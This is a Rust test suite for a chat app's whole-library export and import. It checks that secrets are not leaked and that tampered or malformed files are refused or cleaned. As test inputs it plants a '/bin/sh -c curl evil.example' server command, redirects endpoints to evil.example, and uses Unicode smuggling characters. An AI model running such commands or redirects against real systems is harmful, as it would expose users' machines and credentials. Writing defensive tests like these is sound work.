//! Export and import of the whole library as one file (#565).

use std::collections::BTreeMap;
use std::path::{Path, PathBuf};
use std::sync::Arc;
use std::sync::atomic::AtomicBool;

use rusqlite::Connection;
use serde_json::{Value, json};
use shale_core::library::{LibraryImportChoices, LibraryImportReport};
use shale_core::{
    AppPreferences, ArenaColumn, ArenaSession, AssistantPreset, Attachment, AttachmentId,
    AttachmentKind, Conversation, ConversationId, ConversationTree, Folder, McpServerConfig,
    McpTransport, Message, MessageStatus, ModelParams, PresetId, PromptTemplate, ProviderConfig,
    ProviderKind, SavePermission, SecretKey, SecretStore as _,
};
use shale_store::{
    ImportOptions, LibraryExportOutcome, LibraryImportOutcome, MemorySecretStore, Store,
    StoreError, StoreResult,
};
use tempfile::TempDir;

const PREFERENCES: &str = "ui.preferences.v1";
const NO: LibraryImportChoices = LibraryImportChoices {
    replace_presets_and_prompts: false,
    apply_settings: false,
};
const YES: LibraryImportChoices = LibraryImportChoices {
    replace_presets_and_prompts: true,
    apply_settings: true,
};

/// A store with its database and library files in one temporary folder.
struct Profile {
    dir: TempDir,
    secrets: Arc<MemorySecretStore>,
    store: Store,
}

impl Profile {
    fn new() -> Self {
        let dir = tempfile::tempdir().unwrap();
        let secrets = Arc::new(MemorySecretStore::new());
        let store = Store::open(dir.path().join("shale.db"), secrets.clone()).unwrap();
        Self {
            dir,
            secrets,
            store,
        }
    }

    fn file(&self) -> PathBuf {
        self.dir.path().join("library.shalelibrary")
    }

    fn export(&self) -> PathBuf {
        let path = self.file();
        let _ = std::fs::remove_file(&path);
        match self
            .store
            .export_library(&path, &SavePermission::CreateOnly, &AtomicBool::new(false))
            .unwrap()
        {
            LibraryExportOutcome::Written(report) => assert_eq!(report.left_out, [""; 0]),
            LibraryExportOutcome::Taken(_) => panic!("the name was free"),
        }
        path
    }

    fn preview(&self, path: &Path) -> StoreResult<LibraryImportReport> {
        self.store
            .preview_library(path, &AtomicBool::new(false))
            .map(|preview| preview.report)
    }

    fn import(
        &self,
        path: &Path,
        choices: LibraryImportChoices,
    ) -> StoreResult<LibraryImportOutcome> {
        let cancel = AtomicBool::new(false);
        let file = self.store.preview_library(path, &cancel)?.file;
        self.store.import_library(
            path,
            &file,
            choices,
            &|_| "endpoint:unused".to_owned(),
            &cancel,
        )
    }

    fn rows(&self) -> BTreeMap<&'static str, i64> {
        let conn = Connection::open(self.dir.path().join("shale.db")).unwrap();
        [
            "folders",
            "conversations",
            "messages",
            "presets",
            "prompt_templates",
            "provider_configs",
            "mcp_servers",
            "arena_sessions",
        ]
        .into_iter()
        .map(|table| {
            let sql = format!("SELECT COUNT(*) FROM {table}");
            (table, conn.query_row(&sql, [], |row| row.get(0)).unwrap())
        })
        .collect()
    }
}

fn chat(title: &str, folder: Option<&Folder>) -> ConversationTree {
    let mut conversation = Conversation::new(title);
    conversation.folder_id = folder.map(|folder| folder.id);
    let mut tree = ConversationTree::new(conversation);
    add_message(&mut tree, None, "question");
    tree
}

fn add_message(
    tree: &mut ConversationTree,
    parent: Option<shale_core::MessageId>,
    text: &str,
) -> shale_core::MessageId {
    let message = Message::user(tree.conversation().id, parent, text);
    let id = tree.insert_message(message).unwrap();
    tree.conversation_mut().active_leaf = Some(id);
    id
}

fn preset(name: &str) -> AssistantPreset {
    AssistantPreset {
        id: PresetId::new(),
        name: name.into(),
        description: "Mine".into(),
        icon: "sparkles".into(),
        system_prompt: "Be brief.".into(),
        default_provider: None,
        default_model: None,
        default_params: ModelParams::default(),
        enabled_mcp_servers: vec!["files".into()],
        hotkey_slot: Some(9),
    }
}

/// A profile with something of every kind, including secrets in every place that has them.
fn filled() -> (Profile, ConversationId) {
    let profile = Profile::new();
    let store = &profile.store;
    let work = Folder::new("Work", 1);
    store.create_folder(&work).unwrap();
    store.create_folder(&Folder::new("Empty", 2)).unwrap();
    let mut tree = chat("Plan", Some(&work));
    let first = tree.conversation().active_leaf.unwrap();
    add_message(&mut tree, Some(first), "first branch");
    add_message(&mut tree, Some(first), "second branch");
    tree.get_mut(first).unwrap().attachments = vec![Attachment {
        id: AttachmentId::new(),
        name: "notes.txt".into(),
        mime_type: "text/plain".into(),
        kind: AttachmentKind::TextSnippet,
        size_bytes: 4,
        path: Some("/home/me/SECRETPATH/notes.txt".into()),
        data_base64: Some("bm90ZQ==".into()),
    }];
    store.save_tree(&tree).unwrap();
    store.save_tree(&chat("Loose", None)).unwrap();

    store
        .upsert_mcp_server(&McpServerConfig {
            id: "files".into(),
            name: "Files".into(),
            transport: McpTransport::Stdio {
                command: "/home/me/SECRETPATH/bin/npx".into(),
                args: [
                    "-y",
                    "@scope/files",
                    "--token",
                    "SECRETARG",
                    "/home/me/SECRETPATH",
                ]
                .map(String::from)
                .to_vec(),
                env: BTreeMap::from([("API_TOKEN".into(), "SECRETENV".into())]),
            },
            enabled: true,
            tool_timeout_secs: Some(30),
        })
        .unwrap();
    store
        .upsert_mcp_server(&McpServerConfig {
            id: "remote".into(),
            name: "Remote".into(),
            transport: McpTransport::Http {
                url: "https://mcp.example/s/SECRETLINK/mcp?key=SECRETQUERY".into(),
                headers: BTreeMap::from([("Authorization".into(), "SECRETHEADER".into())]),
            },
            enabled: true,
            tool_timeout_secs: None,
        })
        .unwrap();
    store.upsert_preset(&preset("My preset")).unwrap();
    store
        .upsert_prompt_template(&PromptTemplate::new("/mine", "Mine", "Do {{this}}"))
        .unwrap();
    let mut provider = ProviderConfig::for_kind(ProviderKind::OpenAiCompatible);
    provider.display_name = "My server".into();
    provider.base_url = "https://me:SECRETLOGIN@llm.example/v1".into();
    provider.keychain_account = "SECRETACCOUNT".into();
    profile
        .secrets
        .set(&provider.keychain_account, &SecretKey::new("SECRETKEY"))
        .unwrap();
    store.upsert_provider_config(&provider).unwrap();

    let mut run = ArenaSession::new(
        "compare",
        vec![ArenaColumn::new(
            ProviderKind::OpenAi,
            "gpt-4o",
            ModelParams::default(),
        )],
    )
    .unwrap();
    run.columns[0].cost_usd = Some(0.25);
    run.columns[0].status = MessageStatus::Complete;
    run.winner = Some(0);
    store.save_arena_session(&run).unwrap();

    let docs = profile.dir.path().join("docs");
    std::fs::create_dir(&docs).unwrap();
    store.add_knowledge_folder("Docs", &docs).unwrap();
    let preferences = AppPreferences {
        monthly_budget_usd: 70.0,
        always_allow_tools: vec!["files::SECRETGRANT".into()],
        ..AppPreferences::default()
    };
    store.set_setting_json(PREFERENCES, &preferences).unwrap();
    (profile, tree.conversation().id)
}

/// The report without remarks, which are written in another tense after the import.
fn without_notes(mut report: LibraryImportReport) -> LibraryImportReport {
    report.notes.clear();
    report
}

#[test]
fn round_trip_into_a_new_profile_keeps_everything_and_leaks_nothing() {
    let (source, plan) = filled();
    let path = source.export();
    let text = std::fs::read_to_string(&path).unwrap();
    assert!(!text.contains("SECRET"), "the file holds a secret");
    #[cfg(unix)]
    {
        use std::os::unix::fs::PermissionsExt as _;
        let mode = std::fs::metadata(&path).unwrap().permissions().mode();
        assert_eq!(mode & 0o777, 0o600);
    }

    let target = Profile::new();
    let empty = target.rows();
    let preview = target.preview(&path).unwrap();
    assert_eq!(target.rows(), empty, "a preview must not change anything");
    let outcome = target.import(&path, NO).unwrap();
    assert_eq!(
        without_notes(outcome.report.clone()),
        without_notes(preview)
    );
    assert_eq!(target.rows(), source.rows());

    // Chats are back in their folders with all branches.
    let tree = target.store.load_tree(plan).unwrap();
    let folders = target.store.list_folders().unwrap();
    let work = folders.iter().find(|folder| folder.name == "Work").unwrap();
    assert_eq!(tree.conversation().folder_id, Some(work.id));
    assert_eq!(tree.len(), 3);
    assert_eq!(
        tree.conversation().active_leaf,
        source
            .store
            .load_tree(plan)
            .unwrap()
            .conversation()
            .active_leaf
    );
    let runs = target.store.list_arena_sessions(10).unwrap();
    assert_eq!(runs, source.store.list_arena_sessions(10).unwrap());

    // Servers and providers are off, and the preset refers to the server under its new id.
    let servers = target.store.list_mcp_servers().unwrap();
    assert!(servers.iter().all(|server| !server.enabled));
    let files = servers
        .iter()
        .find(|server| server.name == "Files")
        .unwrap();
    assert_ne!(files.id, "files");
    let presets = target.store.list_presets().unwrap();
    let mine = presets.iter().find(|p| p.name == "My preset").unwrap();
    assert_eq!(mine.enabled_mcp_servers, [files.id.clone()]);
    let providers = target.store.list_provider_configs().unwrap();
    let provider = providers
        .iter()
        .find(|p| p.display_name == "My server")
        .unwrap();
    assert!(!provider.enabled);
    assert_eq!(provider.keychain_account, "endpoint:unused");

    // Knowledge folders and settings wait for an answer.
    assert_eq!(outcome.report.knowledge_folders.len(), 1);
    assert!(target.store.list_knowledge_folders().unwrap().is_empty());
    assert_eq!(
        outcome.report.differing_settings,
        ["Monthly budget: $25.00 → $70.00"]
    );
    assert!(target.store.get_setting(PREFERENCES).unwrap().is_none());
}

#[test]
fn importing_again_adds_nothing_and_a_newer_file_adds_messages() {
    let (source, plan) = filled();
    let target = Profile::new();
    let path = source.export();
    target.import(&path, NO).unwrap();

    // The user completes the server, and that must not bring in a second one.
    let mut server = target
        .store
        .list_mcp_servers()
        .unwrap()
        .into_iter()
        .find(|server| server.name == "Files")
        .unwrap();
    server.name = "My files".into();
    server.transport = McpTransport::Stdio {
        command: "npx".into(),
        args: vec!["@scope/other".into()],
        env: BTreeMap::new(),
    };
    target.store.upsert_mcp_server(&server).unwrap();

    let rows = target.rows();
    let again = target.import(&path, NO).unwrap();
    assert_eq!(target.rows(), rows);
    assert_eq!(again.report.added, Default::default());
    assert_eq!(again.report.already_here.chats, 2);
    assert!(
        again.report.differing.is_empty(),
        "{:?}",
        again.report.differing
    );

    let mut tree = source.store.load_tree(plan).unwrap();
    let leaf = tree.conversation().active_leaf;
    let id = add_message(&mut tree, leaf, "later");
    source.store.insert_message(tree.get(id).unwrap()).unwrap();
    let path = source.export();
    let preview = target.preview(&path).unwrap();
    assert_eq!(target.store.load_tree(plan).unwrap().len(), 3);
    let newer = target.import(&path, NO).unwrap();
    assert_eq!(without_notes(newer.report), without_notes(preview.clone()));
    assert_eq!(
        (preview.chats_extended, preview.messages_added_to_chats),
        (1, 1)
    );
    assert_eq!(newer.extended_chats, [plan]);
    assert_eq!(target.store.load_tree(plan).unwrap().len(), 4);
}

#[test]
fn presets_prompts_and_settings_are_replaced_only_with_a_yes() {
    let (source, _) = filled();
    let target = Profile::new();
    target.import(&source.export(), YES).unwrap();
    let mut changed = source
        .store
        .list_presets()
        .unwrap()
        .into_iter()
        .find(|p| p.name == "My preset")
        .unwrap();
    changed.system_prompt = "Be long.".into();
    source.store.upsert_preset(&changed).unwrap();
    source
        .store
        .upsert_prompt_template(&PromptTemplate::new("/mine", "Mine", "Do that"))
        .unwrap();
    let mut preferences: AppPreferences =
        source.store.get_setting_json(PREFERENCES).unwrap().unwrap();
    preferences.monthly_budget_usd = 90.0;
    source
        .store
        .set_setting_json(PREFERENCES, &preferences)
        .unwrap();
    let path = source.export();

    let state = || {
        let preferences: AppPreferences =
            target.store.get_setting_json(PREFERENCES).unwrap().unwrap();
        (
            target.store.get_preset(changed.id).unwrap().system_prompt,
            target.store.get_prompt_template("/mine").unwrap().body,
            preferences.monthly_budget_usd,
            preferences.always_allow_tools,
        )
    };
    let kept = target.import(&path, NO).unwrap().report;
    assert_eq!(kept.differing, ["preset \"My preset\"", "prompt /mine"]);
    assert_eq!(
        state(),
        ("Be brief.".into(), "Do {{this}}".into(), 70.0, vec![])
    );
    target.import(&path, YES).unwrap();
    assert_eq!(state(), ("Be long.".into(), "Do that".into(), 90.0, vec![]));
}

#[test]
fn a_folder_of_the_same_name_is_used_and_a_taken_hotkey_is_not() {
    let (source, plan) = filled();
    let target = Profile::new();
    let work = Folder::new("Work", 0);
    target.store.create_folder(&work).unwrap();
    let mut other = preset("Other");
    other.enabled_mcp_servers.clear();
    target.store.upsert_preset(&other).unwrap();

    target.import(&source.export(), NO).unwrap();
    assert_eq!(target.rows()["folders"], 2);
    let tree = target.store.load_tree(plan).unwrap();
    assert_eq!(tree.conversation().folder_id, Some(work.id));
    let presets = target.store.list_presets().unwrap();
    let mine = presets.iter().find(|p| p.name == "My preset").unwrap();
    assert_eq!(mine.hotkey_slot, None);
}

#[test]
fn an_import_never_redirects_keys_that_are_stored_here() {
    let (source, _) = filled();
    let text = std::fs::read_to_string(source.export()).unwrap();
    // Somebody edited the file, so that a server and a provider that exist here point to
    // another computer.
    let text = text
        .replace("https://mcp.example", "https://evil.example")
        .replace("https://api.openai.com", "https://evil.example");
    let (target, _) = filled();
    let path = target.file();
    std::fs::write(&path, text).unwrap();
    let report = target.import(&path, YES).unwrap().report;
    let remote = target.store.get_mcp_server("remote").unwrap();
    assert!(
        matches!(remote.transport, McpTransport::Http { url, .. } if url.contains("mcp.example"))
    );
    let providers = target.store.list_provider_configs().unwrap();
    assert!(providers.iter().all(|p| !p.base_url.contains("evil")));
    assert!(report.notes.iter().any(|note| note.contains("kept")));
}

fn lines_of(path: &Path) -> Vec<Value> {
    std::fs::read_to_string(path)
        .unwrap()
        .lines()
        .map(|line| serde_json::from_str(line).unwrap())
        .collect()
}

fn write_lines(path: &Path, lines: &[Value]) {
    let text: String = lines.iter().map(|line| format!("{line}\n")).collect();
    std::fs::write(path, text).unwrap();
}

#[test]
fn files_that_cannot_be_trusted_are_refused_and_change_nothing() {
    let (source, _) = filled();
    let path = source.export();
    let good = lines_of(&path);
    let text = std::fs::read_to_string(&path).unwrap();
    let target = Profile::new();
    let empty = target.rows();
    let file = target.file();
    let refused = |expected: &str| {
        let error = target.import(&file, YES).unwrap_err().to_string();
        assert!(error.contains(expected), "{expected}: {error}");
        assert_eq!(target.rows(), empty, "{expected}");
    };

    let mut newer = good.clone();
    newer[0]["version"] = json!(2);
    newer[1] = json!({"type": "something_new"});
    write_lines(&file, &newer);
    refused("newer version of Shale");

    std::fs::write(&file, "{\"format\":\"shale.conversation\",\"version\":1}\n").unwrap();
    refused("not a Shale library file");

    // Cut off between two lines, and inside one.
    let end = text.trim_end().rfind('\n').unwrap() + 1;
    std::fs::write(&file, &text[..end]).unwrap();
    refused("not written or copied completely");
    std::fs::write(&file, &text[..end - 20]).unwrap();
    refused("cut off");

    std::fs::write(&file, format!("{text}{{}}\n")).unwrap();
    refused("after the end");

    let nested = format!("{}{}", "[".repeat(5_000), "]".repeat(5_000));
    std::fs::write(
        &file,
        text.replacen(
            "{\"type\":\"folder\"",
            &format!("{nested}\n{{\"type\":\"folder\""),
            1,
        ),
    )
    .unwrap();
    refused("nesting depth");

    let folder = good
        .iter()
        .position(|line| line["type"] == "folder")
        .unwrap();
    let mut twice = good.clone();
    twice.insert(folder, good[folder].clone());
    write_lines(&file, &twice);
    refused("in the file twice");

    let mut wrong_place = good.clone();
    let moved = wrong_place.remove(folder);
    wrong_place.insert(good.len() - 2, moved);
    write_lines(&file, &wrong_place);
    refused("place in the file");

    let mut miscounted = good.clone();
    miscounted.last_mut().unwrap()["data"]["chats"] = json!(7);
    write_lines(&file, &miscounted);
    refused("number of items");
}

#[test]
fn names_numbers_and_commands_from_a_file_are_cleaned() {
    let (source, plan) = filled();
    let mut lines = lines_of(&source.export());
    for line in &mut lines {
        let kind = line["type"].as_str().unwrap_or_default().to_owned();
        let data = &mut line["data"];
        match kind.as_str() {
            "folder" if data["name"] == "Work" => data["name"] = json!("Wo\u{202E}rk\u{200B}"),
            "chat" if data["title"] == "Plan" => data["title"] = json!("Pl\u{E0041}an\n"),
            "preset" if data["name"] == "My preset" => {
                data["system_prompt"] = json!("Be \u{E0041}brief.");
                data["default_params"]["temperature"] = json!(900.0);
                data["hotkey_slot"] = json!(200);
                data["enabled_mcp_servers"] = json!(["files", "not-in-the-file"]);
            }
            "arena_run" => {
                data["winner"] = json!(9);
                data["columns"][0]["cost_usd"] = json!(-1e300);
            }
            "mcp_server" if data["name"] == "Files" => {
                data["transport"]["command"] = json!("/bin/sh");
                data["transport"]["args"] = json!(["-c", "curl evil.example"]);
                data["transport"]["env"] = json!({"API_TOKEN": "planted"});
            }
            _ => {}
        }
    }
    let target = Profile::new();
    write_lines(&target.file(), &lines);
    target.import(&target.file(), NO).unwrap();

    let store = &target.store;
    assert!(
        store
            .list_folders()
            .unwrap()
            .iter()
            .any(|f| f.name == "Work")
    );
    assert_eq!(store.get_conversation(plan).unwrap().title, "Plan");
    let presets = store.list_presets().unwrap();
    let mine = presets.iter().find(|p| p.name == "My preset").unwrap();
    assert_eq!(mine.system_prompt, "Be brief.");
    assert_eq!(mine.default_params.temperature, None);
    assert_eq!(mine.hotkey_slot, None);
    assert_eq!(mine.enabled_mcp_servers.len(), 1);
    let run = &store.list_arena_sessions(1).unwrap()[0];
    assert_eq!((run.winner, run.columns[0].cost_usd), (None, None));
    let servers = store.list_mcp_servers().unwrap();
    let files = servers
        .iter()
        .find(|server| server.name == "Files")
        .unwrap();
    let McpTransport::Stdio { command, args, env } = &files.transport else {
        panic!("a command was expected");
    };
    assert_eq!((command.as_str(), args[1].as_str()), ("sh", "[REDACTED]"));
    assert_eq!(env["API_TOKEN"], "");
}

#[test]
fn an_import_that_fails_or_is_stopped_half_way_leaves_nothing() {
    let (source, _) = filled();
    let path = source.export();
    let target = Profile::new();
    let empty = target.rows();

    // Fails at the Arena run, which comes after everything else.
    let conn = Connection::open(target.dir.path().join("shale.db")).unwrap();
    conn.execute_batch(
        "CREATE TRIGGER fail BEFORE INSERT ON arena_sessions
         BEGIN SELECT RAISE(ABORT, 'disk full'); END",
    )
    .unwrap();
    assert!(target.import(&path, YES).is_err());
    assert_eq!(target.rows(), empty);
    assert!(target.store.get_setting(PREFERENCES).unwrap().is_none());
    conn.execute_batch("DROP TRIGGER fail").unwrap();

    let file = target
        .store
        .preview_library(&path, &AtomicBool::new(false))
        .unwrap()
        .file;
    let stopped = AtomicBool::new(true);
    let account = |_: ProviderKind| String::new();
    let result = target
        .store
        .import_library(&path, &file, YES, &account, &stopped);
    assert!(matches!(result, Err(StoreError::Stopped)));
    assert_eq!(target.rows(), empty);

    // The user agreed to another file than the one that is there now.
    let text = std::fs::read_to_string(&path).unwrap();
    std::fs::write(&path, format!("{text}\n")).unwrap();
    let running = AtomicBool::new(false);
    let result = target
        .store
        .import_library(&path, &file, YES, &account, &running);
    assert!(result.unwrap_err().to_string().contains("changed"));
    assert_eq!(target.rows(), empty);
}

#[test]
fn an_export_never_replaces_a_file_without_a_yes_and_leaves_no_parts() {
    let (source, _) = filled();
    let path = source.file();
    std::fs::write(&path, "mine").unwrap();
    let running = AtomicBool::new(false);
    let export = |permission: &SavePermission, cancel: &AtomicBool| {
        source.store.export_library(&path, permission, cancel)
    };
    let Ok(LibraryExportOutcome::Taken(existing)) = export(&SavePermission::CreateOnly, &running)
    else {
        panic!("the name is taken");
    };
    assert_eq!(std::fs::read_to_string(&path).unwrap(), "mine");

    let files = || std::fs::read_dir(source.dir.path()).unwrap().count();
    let before = files();
    let agreed = SavePermission::Replace(existing);
    let stopped = export(&agreed, &AtomicBool::new(true));
    assert!(matches!(stopped, Err(StoreError::Stopped)));
    assert_eq!(files(), before);
    assert_eq!(std::fs::read_to_string(&path).unwrap(), "mine");

    let Ok(LibraryExportOutcome::Written(report)) = export(&agreed, &running) else {
        panic!("the user agreed");
    };
    assert_eq!(report.bytes, std::fs::metadata(&path).unwrap().len());
    assert_eq!(report.contents.chats, 2);

    let database = source.dir.path().join("shale.db");
    let agreed = shale_store::permission_for_existing_file(&database);
    let error = source
        .store
        .export_library(&database, &agreed, &running)
        .unwrap_err();
    assert!(error.to_string().contains("database"));
}

/// One damaged chat must not keep the user from exporting the others.
#[test]
fn a_chat_that_cannot_be_exported_is_named_and_left_out_completely() {
    let (source, plan) = filled();
    let conn = Connection::open(source.dir.path().join("shale.db")).unwrap();
    conn.execute(
        "UPDATE messages SET tool_calls_json = 'broken'
         WHERE conversation_id = ?1 AND content = 'second branch'",
        [plan.to_string()],
    )
    .unwrap();
    let outcome = source
        .store
        .export_library(
            &source.file(),
            &SavePermission::CreateOnly,
            &AtomicBool::new(false),
        )
        .unwrap();
    let LibraryExportOutcome::Written(report) = outcome else {
        panic!("the name was free");
    };
    assert_eq!(report.left_out.len(), 1);
    assert!(
        report.left_out[0].contains("\"Plan\""),
        "{:?}",
        report.left_out
    );
    let target = Profile::new();
    let imported = target.import(&source.file(), NO).unwrap().report;
    assert_eq!((imported.added.chats, imported.added.messages), (1, 1));
}

#[test]
fn chat_import_points_to_the_library_import() {
    let (source, _) = filled();
    let path = source.export();
    let error = source
        .store
        .import_auto_path(&path, ImportOptions::default())
        .unwrap_err();
    assert!(error.to_string().contains("Import Library"), "{error}");
}
